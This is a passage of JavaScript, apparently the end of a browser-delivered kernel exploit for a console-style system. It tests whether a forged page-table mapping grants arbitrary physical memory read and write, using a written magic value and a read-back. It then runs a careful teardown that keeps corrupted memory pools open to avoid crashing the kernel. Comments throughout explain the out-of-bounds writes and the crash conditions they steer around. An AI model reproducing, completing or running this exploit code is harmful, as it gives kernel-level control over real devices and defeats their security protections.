              PH.page_r1 = dws(wmp.va, 32);
              p.read4(wmp.va.add32(0x1800));
              PH.page_r2 = dws(wmp.va, 32);
              PH.page_at_0x1000 = dws(wmp.va.add32(0x1000), 8);
              var nz = 0;
              for (var pz = 0; pz < 32; pz++) {
                if (PH.page_r1[pz] !== "0x0") nz++;
                if (PH.page_r2[pz] !== "0x0") nz++;
              }
              PH.nonzero_dwords = nz;
              // pgo_alloc bzeroes what it hands out, so a zero read proves
              // nothing either way. Write and read back instead.
              p.write4(wmp.va.add32(0x40), 0xC0DE1404);
              p.read4(wmp.va.add32(0x1800));
              PH.magic_r1 = h32(p.read4(wmp.va.add32(0x40)));
              p.read4(wmp.va.add32(0x1800));
              PH.magic_r2 = h32(p.read4(wmp.va.add32(0x40)));
              PH.WRITABLE = (PH.magic_r1 === "0xc0de1404")
                         || (PH.magic_r2 === "0xc0de1404");
              PH.PHYS_OK = PH.WRITABLE;
              PH.reading2 = PH.WRITABLE
                ? "THE WRAPPED MAPPING IS READ/WRITE. With the full 48-bit wrap "
                + "the base is 0xFFFFFFFFFFFF0000 regardless of its old value, "
                + "so this VA is physical (desc<<16)-0x10000 and desc came from "
                + "the forged bitmap path => physical 0. That is an arbitrary "
                + "physical WRITE at desc = (P + 0x10000) >> 16."
                : "the magic did not read back -- the mapping is not usable; "
                + "quote map654, errno654 and the counters, do not conclude.";
              PH.reading = nz > 0
                ? "NON-ZERO DATA at the wrapped physical address. A blockpool "
                + "page is bzero'd by pgo_alloc, so content that is not zero "
                + "did NOT come from DMEM -- the PTE points somewhere else, "
                + "which is the wrap working. Quote page_r1/page_r2."
                : "all zero. That is what a normal freshly-bzero'd DMEM block "
                + "also looks like, so it neither proves nor refutes the wrap. "
                + "The decisive follow-up is a J whose predicted physical holds "
                + "known kernel bytes.";
              CK("PHYS-READ", "nonzero dwords " + nz + " of 64; r1[0..3] "
                 + PH.page_r1.slice(0, 4).join(","));
            }
          }
        }
        out.I_phys = PH;
      }

      out.H_keep = { A: cnt(WIN.Afd), V: cnt(WIN.Vfd), W: cnt(WIN.Wfd),
        A_safe_to_close: sum0(cnt(WIN.Afd)), V_safe_to_close: sum0(cnt(WIN.Vfd)),
        W_safe_to_close: sum0(cnt(WIN.Wfd)),
        note: "left OPEN on purpose. Do NOT close the page while a false "
            + "safe_to_close is listed -- the destructor would descend a "
            + "bitmap with no bits and tzcnt has no zero check." };
      CK("KEEP", "A " + out.H_keep.A + " V " + out.H_keep.V + " W " + out.H_keep.W);
    }
  } catch (ex) { out.EXC = "" + ex; CK("EXC", "" + ex); }

  // ====================== TEARDOWN =================================
  CK("TEARDOWN", "draining and closing " + pools.length + " pools, keeping "
     + keep.length);
  var td = { kept: [], closed: 0, failures: [] };
  try {
    for (var t3 = 0; t3 < pools.length; t3++) {
      var fd = pools[t3], isKeep = false;
      for (var kk = 0; kk < keep.length; kk++) if (keep[kk] === fd) isKeep = true;
      if (isKeep) { td.kept.push("fd" + fd + " OPEN on purpose (" + cnt(fd) + ")");
        srNote(fd); continue; }
      // A pool that issued or received an OOB write ends with a phantom free
      // count and no matching bit. Draining it to 0 lets 82627DA0 skip its
      // release loop -- but the drain itself goes through the borrow arm
      // 8262C361, and once the real bits are gone that arm can only hand back
      // a BOGUS block, whose 654 PTE is exactly the gbase_gvmsw_invalidate_tlb
      // vmid:-1 condition the UART caught. Fire L measured A going
      // "3,0,0,0" -> mmap -> "2,0,0,1", i.e. every A mmap is a borrow.
      // So: drain only while the count is actually DECREASING, and if it ever
      // stalls, stop and leave the pool OPEN rather than map a bogus block or
      // hand a desynchronized bitmap to the destructor.
      var prev = null, guard = 0, stalled = false, steps = [];
      while (guard++ < 8) {
        var c = ("" + cnt(fd)).split(",");
        if (c.length !== 4) { stalled = true; break; }
        var sfree = (parseInt(c[0],16)|0) + (parseInt(c[1],16)|0);
        if (sfree === 0) break;
        if (prev !== null && sfree >= prev) { stalled = true;
          steps.push("stalled at " + sfree); break; }
        prev = sfree;
        CK("DRAIN", "fd" + fd + " free sum " + sfree + ", borrowing one");
        var md = callAddr(WANT[477].addr, 0, 0x200000, PROT, SHR, fd, 0);
        if ((md.lo|0) === -1) { stalled = true;
          steps.push("mmap failed errno " + E()); break; }
        steps.push(hx(md.hi, md.lo) + " -> " + cnt(fd));
      }
      var af = cnt(fd);
      if (!sum0(af)) {
        td.failures.push("fd" + fd + " LEFT OPEN, counters " + af
          + (stalled ? " (drain stalled: " + steps.join(" | ") + ")" : ""));
        td.kept.push("fd" + fd + " left open because the drain stalled at " + af);
        srNote(fd);
        CK("NO-CLOSE", "fd" + fd + " left open, " + af
           + " -- closing it would run 82627DA0 on an empty bitmap");
        continue;
      }
      CK("CLOSE", "fd" + fd + " drained to " + af + ", closing");
      var rcc = callAddr(WANT[6].addr, fd).i32|0;
      if (rcc === 0) td.closed++;
      else { td.failures.push("fd" + fd + " close " + rcc + " after " + af);
             srNote(fd); }
    }
    // the neighbourhood, last and in reverse: it had to outlive every OOB
    // write, and its pools never imported, so counters are 0 and 82627DA0
    // skips its release walk entirely (82627df0 freeA+freeB <= 0).
    td.nb_closed = 0; td.nb_skipped = [];
    if (typeof gpool !== "undefined") {
      CK("NB-CLOSE", "closing " + gpool.length + " neighbourhood pools, reverse");
      for (var n1 = gpool.length - 1; n1 >= 0; n1--) {
        var nfd = gpool[n1], nc = cnt(nfd);
        if (!sum0(nc)) {
          td.nb_skipped.push("fd" + nfd + " LEFT OPEN, counters " + nc);
          srNote(nfd);
          continue;
        }
        if ((callAddr(WANT[6].addr, nfd).i32|0) === 0) td.nb_closed++;
        else { td.nb_skipped.push("fd" + nfd + " close failed"); srNote(nfd); }
      }
      if (!td.nb_skipped.length) td.nb_skipped = "none";
      CK("NB-DONE", td.nb_closed + " of " + gpool.length + " closed, skipped "
         + td.nb_skipped);
    }
    if (!td.failures.length) td.failures = "none";
    td.close_dmem = callAddr(WANT[6].addr, dfd).i32|0;
  } catch (ex2) { td.EXC = "" + ex2; CK("TEARDOWN-EXC", "" + ex2); }

  srRun(srLeft, "post-teardown");

  try { window.__SR_SAFE = !!sr.SAFE; window.__SR = sr; } catch (srFinalErr) { }
  r.Z = out; r.Z_teardown = td;
  if (sr.SAFE === false && sr.VERDICT !== "NOT-RUN")
    r.HALTED = "unsafe exit: " + (sr.HALT || sr.VERDICT)
      + "; do not close the browser or kill the page process";
  CK("END", "fire BH complete, GATE=" + (out.F_GATE ? "pass" : "none")
     + " TRIPLE=" + (out.G_triple ? out.G_triple.TRIPLE : "n/a")
     + " SAFE-RELEASE=" + sr.VERDICT
     + " (exit is " + (sr.SAFE ? "SAFE" : "NOT SAFE") + ")");
  return r;
})()
